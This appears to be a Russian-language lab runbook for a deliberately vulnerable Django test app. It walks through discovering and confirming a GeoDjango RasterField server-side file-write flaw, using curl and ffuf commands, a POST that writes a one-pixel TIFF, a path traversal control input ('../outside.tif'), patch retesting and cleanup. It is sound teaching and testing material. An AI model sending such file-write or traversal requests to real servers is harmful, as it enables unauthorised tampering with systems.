# LAB-14 — Server-side file write через GeoDjango RasterField (CVE-2026-124827)

## 1. Паспорт сценария

| Поле | Значение |
|---|---|
| ID | LAB-14 |
| Название | Django GeoDjango RasterField: запись GDAL-файла по управляемому имени |
| Объект | Playlist Bridge, только broken + vulnerable Compose overlay |
| CWE | CWE-73 — External Control of File Name or Path |
| CVE | CVE-2026-124827 |
| Уязвимая версия стенда | Django 6.1.3 |
| Исправленные версии | Django 6.1.4, 6.0.11, 5.2.20 |
| Компонент | django.contrib.gis.db.models.RasterField + GDAL |
| PoC boundary | Только однопиксельный TIFF в /tmp/playlist-bridge-lab14/; без webshell, автозагрузки, запуска кода и записи вне выделенного каталога |
| CVSS 3.1 для этого LAB | **8.8 — High**; CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H |
| CVSS 4.0 для этого LAB | **8.7 — High**; CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N |
| CVE upstream | CVSS 3.1 **8.8 High**; CVSS 4.0 **8.7 High** — upstream vector также учитывает PR:L |
| WSTG | Not applicable — GeoDjango RasterField assignment/file-write не имеет прямого отдельного WSTG test ID; связать с CWE-73 |

Django подтверждает, что присваивание raster data definition с пользовательским name и нестандартным driver может заставить GDAL записать файл по контролируемому пути. RasterField доступен через ModelForm/admin/writable serializer; исправление устанавливает editable=False по умолчанию и отклоняет dict/JSON с non-default driver, если значение не обёрнуто в доверенный GDALRaster. См. официальный advisory: https://www.djangoproject.com/weblog/2026/dec/02/security-releases/

## 2. Цель и гипотезы

1. Обнаружить доступный HTTP маршрут и установить, что он принимает POST от авторизованной тестовой сессии.
2. Передать имя синтетического файла, присвоить raster definition в RasterField и прочитать lazy field attribute, чтобы вызвать GDALRaster conversion.
3. Подтвердить создание TIFF-файла внутри изолированного временного каталога.
4. Повторить тест на исправленной версии: RasterField должен отклонить словарь с non-default driver до записи файла.

Данный PoC доказывает server-side file write. Он намеренно не доказывает RCE: запуск драйверных побочных эффектов и выполнение созданного файла запрещены рамками лабораторного сценария. Влияние (CIA): запись файла нарушает целостность файловой системы приложения; последующая компрометация зависит от доступных драйверов, прав процесса и расположения файла и в этом PoC не проверяется.

## 3. Предусловия и тестовые данные

1. Поднять vulnerable overlay:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --build
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

2. Проверить Django и GDAL:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; from django.contrib.gis.gdal import GDAL_VERSION; print('DJANGO=',django.get_version(),'GDAL=',GDAL_VERSION)"
```

Ожидается Django 6.1.3 и доступная GDAL runtime. Если импорт GDAL завершается ошибкой, LAB не готов к запуску; не подменяйте это подтверждением CVE.

3. Проверить reader cookie:

```bash
test -r reader.cookies
chmod 600 reader.cookies
```

4. Проверить тестовую учётную запись:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.contrib.auth import get_user_model; print(get_user_model().objects.filter(username='lab_dast_reader',is_active=True).exists())"
```

## 4. Инструменты

| Инструмент | Назначение |
|---|---|
| curl | HTTP discovery и POST PoC |
| ffuf + SecLists | Ограниченный поиск URL в loopback overlay |
| jq | Анализ JSON evidence |
| Django shell | Проверка RasterField, runtime и GDAL |
| file, sha256sum | Проверка созданного TIFF |
| Docker Compose | Проверка файла внутри контейнера и cleanup |

## 5. Blackbox-разведка и подтверждение

### 5.1 Сбор поверхности приложения

Endpoint на этом этапе неизвестен. Получите ссылки и формы главной страницы:

```bash
curl -sS -D lab14-root.headers -o lab14-root.html http://127.0.0.1:8001/
head -n 1 lab14-root.headers
grep -Eo '(href|src|action)="[^"]+"' lab14-root.html | sort -u
curl -sS -D lab14-robots.headers -o lab14-robots.txt http://127.0.0.1:8001/robots.txt
curl -sS -D lab14-sitemap.headers -o lab14-sitemap.xml http://127.0.0.1:8001/sitemap.xml
```

### 5.2 Поиск кандидатов без заранее заданного endpoint

```bash
printf '%s\n' '_lab' 'api' 'control' 'library' 'accounts' > lab14-prefixes.txt
printf '%s\n' 'cve' 'gis' 'raster' 'upload' > lab14-groups.txt
printf '%s\n' 'raster' 'upload' 'convert' 'export' 'import' 'dataset' 'tiles' 'image' > lab14-actions.txt
ffuf -w lab14-prefixes.txt:P -w lab14-groups.txt:G -u 'http://127.0.0.1:8001/P/G/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab14-discovery-2.json
ffuf -w lab14-prefixes.txt:P -w lab14-groups.txt:G -w lab14-actions.txt:A -u 'http://127.0.0.1:8001/P/G/A/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab14-discovery-3.json
jq -r '.results[] | [.status,.url,.length] | @tsv' lab14-discovery-2.json lab14-discovery-3.json | sort -u
```

Сверьте найденные кандидаты с формой/методом. Словарь намеренно не содержит точный slug закрытого лабораторного handler. Если Blackbox не обнаружил этот маршрут, зафиксируйте отрицательный результат; регистрацию handler и его адрес подтвердите только на Whitebox-этапе через URL resolver. Не выдавайте адрес, извлечённый из исходного кода, за результат Blackbox-разведки.

### 5.3 Проверка метода и авторизации после обнаружения маршрута

Точный slug handler намеренно отсутствует в wordlist discovery выше. Если Blackbox не обнаружил этот URL, не отправляйте следующий запрос на этапе Blackbox: зафиксируйте отрицательный результат и перейдите к Whitebox-разделу 6. После подтверждения URL через resolver разрешается выполнить запрос как Whitebox-guided HTTP validation; источник адреса в evidence должен быть указан именно как Whitebox.

Если маршрут был независимо обнаружен в Blackbox, выполните:

```bash
curl -sS -i --cookie reader.cookies http://127.0.0.1:8001/_lab/cve/django-rasterfield-write/
```

Ожидается отказ для GET (405), поскольку handler принимает POST. Если получен 302, исправьте reader session. Эти ответы не являются успешной эксплуатацией.

### 5.4 Эксплуатация — безопасный file-write PoC

Передайте только имя файла. Сервер формирует минимальный однопиксельный raster definition и принудительно помещает файл в /tmp/playlist-bridge-lab14/. Имя ограничено простым basename; path traversal отклоняется.

```bash
curl -sS --cookie reader.cookies \
  --data-urlencode 'name=lab14-proof.tif' \
  http://127.0.0.1:8001/_lab/cve/django-rasterfield-write/ \
  -o lab14-poc.json
jq '{cve,django_version,written,blocked,file_name,file_size,sha256,output_directory,execution_performed,file_content_executed}' lab14-poc.json
```

Уязвимая Django 6.1.3 должна вернуть written=true, blocked=false, размер и SHA-256 TIFF. execution_performed=false обязательно: PoC проверяет только запись файла.

Проверьте сам файл внутри web-контейнера:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web file /tmp/playlist-bridge-lab14/lab14-proof.tif
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "from pathlib import Path; p=Path('/tmp/playlist-bridge-lab14/lab14-proof.tif'); b=p.read_bytes(); print('EXISTS=',p.is_file(),'SIZE=',len(b),'TIFF_MAGIC=',b[:4].hex()); assert b[:4] in (bytes.fromhex('49492a00'),bytes.fromhex('4d4d002a'))"
```

### 5.5 Negative control: traversal и другой метод

```bash
curl -sS -o lab14-traversal.json -w 'HTTP %{http_code}\n' --cookie reader.cookies --data-urlencode 'name=../outside.tif' http://127.0.0.1:8001/_lab/cve/django-rasterfield-write/
jq . lab14-traversal.json
curl -sS -o lab14-get-control.txt -w 'HTTP %{http_code}\n' --cookie reader.cookies http://127.0.0.1:8001/_lab/cve/django-rasterfield-write/
```

Traversal должен быть отклонён с HTTP 400, GET — HTTP 405. Эти контроли подтверждают ограничения PoC и не заменяют положительный результат записи.

### 5.6 Командный сценарий

Проверить структуру доказательства и убедиться, что файл был записан, но не исполнялся:

```bash
jq -e '.cve == "CVE-2026-124827" and .written == true and .execution_performed == false and .file_content_executed == false' lab14-poc.json
```

## 6. Whitebox-анализ

1. Найти все места использования GeoDjango RasterField и проверяемый handler:

```bash
grep -RIn --exclude-dir=.git 'RasterField' config transfer
grep -n -A65 -B5 'def insecure_django_rasterfield_write' transfer/vulnerable_views.py
grep -n -A6 -B2 'django-rasterfield-write' config/vulnerable_urls.py
```

2. Проверить RasterField и GDAL API из установленного Django:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import inspect; from django.contrib.gis.db.models import RasterField; print(inspect.getsource(RasterField.init_raster) if hasattr(RasterField,'init_raster') else 'VULNERABLE: RasterField has no assignment guard')"
```

3. Подтвердить, что RasterField предназначен для PostGIS backend. Текущий PoC не сохраняет модель в БД: он присваивает dict и затем читает поле, активируя ленивое преобразование SpatialProxy в GDALRaster до SQL persistence. Это позволяет проверять сам путь без добавления PostGIS-сервиса и миграций.

## 7. Фиксация evidence

```bash
jq . lab14-poc.json
sha256sum lab14-poc.json
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web sha256sum /tmp/playlist-bridge-lab14/lab14-proof.tif
```

В отчёт внести Django/GDAL versions, найденный URL и источник обнаружения, POST/HTTP status, имя и размер файла, SHA-256, каталог назначения и границу доказательства (file-write only). Не включать session cookies.

## 8. Remediation

1. Обновить Django до 6.1.4+, 6.0.11+ или 5.2.20+.
2. Не присваивать непроверенный пользовательский dict/JSON в RasterField.
3. Не включать RasterField в admin/ModelForm/writable serializer для недоверенных ролей.
4. Оставить поле editable=False и принимать только валидированный raster object, созданный доверенным кодом.
5. Проверять GDAL drivers, пути вывода, права процесса и filesystem sandbox; патч ограничения file-write не отменяет отдельную проверку SSRF, о которой предупреждает Django.

## 9. Retest исправленной версии

Установить Django 6.1.4 в отдельный patched environment и выполнить регрессионный тест:

```bash
python -m pip install --target /tmp/lab14-django-fixed 'Django==6.1.4'
PYTHONPATH=/tmp/lab14-django-fixed python scripts/security/verify_lab14_fixed_django.py
```

Ожидается GDALException при чтении поля после присваивания dict с non-default driver и отсутствие файла на диске. Исправленный тест не должен оборачивать недоверенный dict в GDALRaster: такая обёртка обозначает доверенное значение и обходит именно защиту от недоверенного ввода.

## 10. Повторная Blackbox-проверка на исправленном runtime

Предыдущий шаг с `--target /tmp/lab14-django-fixed` проверяет RasterField отдельно и не меняет работающий web-контейнер. Для настоящего HTTP retest временно замените Django внутри disposable vulnerable-контейнера. Изменение существует только в слое контейнера; исходники и Compose-файлы репозитория не меняются.

Установите исправленный релиз, перезапустите web и подтвердите версию:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec -u root web python -m pip install --no-cache-dir --no-deps --force-reinstall 'Django==6.1.4'
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print('DJANGO=', django.get_version()); assert django.get_version() == '6.1.4'"
docker compose -f compose.yaml -f compose.vulnerable.yaml restart web
```

Повторите POST и проверьте не только JSON, но и отсутствие файла:

```bash
curl -sS --cookie reader.cookies --data-urlencode 'name=lab14-fixed-proof.tif' http://127.0.0.1:8001/_lab/cve/django-rasterfield-write/ -o lab14-fixed.json
jq -e '.cve == "CVE-2026-124827" and .blocked == true and .written == false and .error == "GDALException"' lab14-fixed.json
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web test ! -e /tmp/playlist-bridge-lab14/lab14-fixed-proof.tif
jq '{django_version,blocked,written,error}' lab14-fixed.json
```

Retest засчитывается только при Django 6.1.4, явном `GDALException`, `blocked=true`, `written=false` и отсутствии TIFF-файла. HTTP 500 без этих доказательств не подходит.

После проверки восстановите исходный vulnerable runtime 6.1.3:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --build --force-recreate web
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "import django; print('RESTORED_DJANGO=', django.get_version()); assert django.get_version() == '6.1.3'"
```

Не переходите к следующей LAB, пока восстановление уязвимой версии не подтверждено.

## 11. Очистка

Удалить только два файла, созданных этим LAB, и пустой каталог:

```bash
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "from pathlib import Path; d=Path('/tmp/playlist-bridge-lab14'); [(d/n).unlink(missing_ok=True) for n in ('lab14-proof.tif','lab14-fixed-proof.tif')]; d.rmdir() if d.exists() and not any(d.iterdir()) else None"
rm -f lab14-root.headers lab14-root.html lab14-robots.headers lab14-robots.txt lab14-sitemap.headers lab14-sitemap.xml lab14-prefixes.txt lab14-groups.txt lab14-actions.txt lab14-discovery-2.json lab14-discovery-3.json lab14-poc.json lab14-traversal.json lab14-get-control.txt lab14-fixed.json
rm -rf /tmp/lab14-django-fixed
```

## 12. Паспорт тест-кейса

| Поле | Значение |
|---|---|
| Предусловие | Django 6.1.3, GDAL доступен, reader session |
| Вход | name=lab14-proof.tif; серверный GTiff raster definition 1×1 |
| Ожидаемое уязвимое поведение | GDAL создаёт TIFF по имени, переданному через RasterField assignment |
| Ожидаемое исправленное поведение | RasterField отклоняет dict с non-default driver при lazy field evaluation до записи файла |
| Доказательство | JSON ответа, файл TIFF, размер, SHA-256, GDAL/Django version |
| Критерий Pass | Файл создаётся только на vulnerable runtime и отсутствует на patched runtime |
| Ограничение | Проверяется server-side file write; RCE, webshell, command execution и запись вне /tmp/playlist-bridge-lab14/ не выполняются |
